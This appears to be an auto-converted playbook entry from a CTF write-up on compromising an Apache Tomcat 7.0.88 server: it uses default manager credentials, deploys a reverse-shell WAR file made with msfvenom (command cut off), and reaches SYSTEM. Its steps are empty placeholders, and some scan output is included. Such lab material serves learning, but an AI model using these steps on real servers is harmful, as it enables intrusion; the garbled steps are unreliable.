---
id: challenge-walkthrough-71ec97
name: Walkthrough (72a961)
description: 1,Recon I think it would be a path to check that. But unluckily, it would not our target. By checking the error page, we can get the default credit By using the default credit tomcat:s3cret We can get the version of system Windows Server 2012 R2, so I think we can use some kernel vulners here, but it would not be our first choice. In this page, I want to go to the /host-manager page, but the default user access denied. But in the bottom of this page, we can deploy a war file here. I’ll use msfvenon to create a windows reverse shell that can be caught with nc: msfvenom -p windows/x64/shell_reve
category: misc
triggers: [walkthrough, general, ctf 11]
tools: [curl, netcat, file, radare2]
artifacts: [.txt, .xml]
requires: [attachment]
auto: false
trusted: false
priority: 30
network: false
validation: imported
source_playbook: jesusgavancho-ctf11-72d2dbadea0d
source_type: challenge
version: 1.0.0
level: technique
depends_on: [misc-category-overview]
references: [skill:misc-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# Walkthrough

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `jesusgavancho-ctf11-72d2dbadea0d.json` (`TECH-53244E33C98D3321`)
**Source validation:** `imported`

## When to use

- Walkthrough
- general
- CTF 11

## Steps

### 1. Documented command 1

Run the documented command 1 and inspect its output.

**Expected:** PORT STATE SERVICE VERSION 8080/tcp open http Apache Tomcat/Coyote JSP engine 1.1 |_http-open-proxy: Proxy might be redirecting requests |_http-favicon: Apache Tomcat |_http-title: Apache Tomcat/7.0.88 |_http-server-header: Apache-Coyote/1.1

### 2. Documented command 2

Run the documented command 2 and inspect its output. Documented artifact: searchsploit Apache Tomcat 7.0.88 ---------------------------------------------------- --------------------------------- Exploit Title | Path ---------------------------------------------------- --------------------------------- Apache Tomcat < 9.0.1 (Beta) / < 8.5.23 / < 8.0.47 | jsp/webapps/42966.py Apache Tomcat < 9.0.1 (Beta) / < 8.5.23 / < 8.0.47 | windows/webapps/42953.txt ---------------------------------------------------- --------------------------------- Shellcodes: No Results

### 3. Documented command 3

Run the documented command 3 and inspect its output. Documented artifact: jar -ft rev_shell.war Picked up _JAVA_OPTIONS: -Dawt.useSystemAAFontSettings=on -Dswing.aatext=true META-INF/ META-INF/MANIFEST.MF WEB-INF/ WEB-INF/web.xml qskeomvjakwawpb.jsp

### 4. Documented command 4

Run the documented command 4 and inspect its output.

**Expected:** whoami nt authority\system

_No executable command or code block was present in the source._

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
